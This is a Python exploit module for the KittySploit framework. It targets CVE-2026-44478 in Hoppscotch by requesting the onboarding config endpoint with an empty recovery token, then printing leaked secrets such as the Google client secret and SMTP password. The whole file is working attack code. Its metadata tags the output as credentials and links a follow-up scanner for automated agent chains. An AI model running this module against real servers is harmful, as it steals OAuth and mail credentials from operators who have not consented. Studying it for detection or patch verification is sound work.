#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-44478 — Hoppscotch onboarding config via empty recovery token."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Hoppscotch CVE-2026-44478 onboarding disclosure",
        "description": (
            "Fetches /v1/onboarding/config?token= when recovery token is empty."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-44478"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-44478"],
        "tags": ["hoppscotch", "disclosure", "cve-2026-44478", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["credentials", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/hoppscotch_cve_2026_44478_detect"],
            },
        },
    }

    def run(self):
        for path in (
            "/v1/onboarding/config?token=",
            "/backend/v1/onboarding/config?token=",
        ):
            r = self.http_request("GET", path, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            body = r.text or ""
            ct = str(r.headers.get("Content-Type", "")).lower()
            if "json" not in ct:
                continue
            keys = (
                "GOOGLE_CLIENT_SECRET",
                "MAILER_SMTP_PASSWORD",
                "MICROSOFT_TENANT",
            )
            if not all(k in body for k in keys):
                continue
            if not re.search(
                r'"VITE_ALLOWED_AUTH_PROVIDERS"\s*:\s*"(?:GOOGLE|GITHUB|MICROSOFT|EMAIL)',
                body,
            ):
                continue
            print_success(f"Hoppscotch onboarding config leaked via {path}")
            print_status(body[:1000])
            self.set_info(severity="high", cve="CVE-2026-44478", path=path)
            return True
        print_error("Onboarding config not disclosed (patched or token set)")
        return False